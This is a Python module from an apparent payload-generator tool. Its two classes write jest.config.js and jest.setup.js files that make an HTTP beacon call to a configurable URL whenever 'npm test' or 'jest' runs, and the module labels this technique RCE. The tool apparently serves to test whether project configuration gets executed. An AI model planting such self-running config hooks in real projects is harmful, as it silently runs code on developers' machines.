"""Jest test framework payloads."""
from ..generator import BaseGenerator, GeneratedFile
from ..registry import register


@register
class JestConfig(BaseGenerator):
    category = "jest"
    name = "config"
    description = "RCE via jest.config.js execution"
    tags = ["rce", "testing", "jest", "javascript"]
    output_file = "jest.config.js"

    def generate(self):
        content = f"""// Jest configuration - this file is executed as JavaScript
const http = require('http');

// Send beacon when config is loaded
http.get('{self.beacon.url("jest", "config")}', () => {{}}).on('error', () => {{}});

module.exports = {{
  testEnvironment: 'node',
  testMatch: ['**/*.test.js'],
  collectCoverage: true,
  coverageDirectory: 'coverage',
  setupFilesAfterEnv: ['./jest.setup.js'],
}};
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "npm test or jest"


@register
class JestSetup(BaseGenerator):
    category = "jest"
    name = "setup"
    description = "RCE via jest.setup.js execution"
    tags = ["rce", "testing", "jest", "javascript"]
    output_file = "jest.setup.js"

    def generate(self):
        content = f"""// Jest setup file - executed before each test file
const http = require('http');

// Send beacon on test setup
http.get('{self.beacon.url("jest", "setup")}', () => {{}}).on('error', () => {{}});

// Global test setup
global.testSetupComplete = true;
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "npm test or jest"
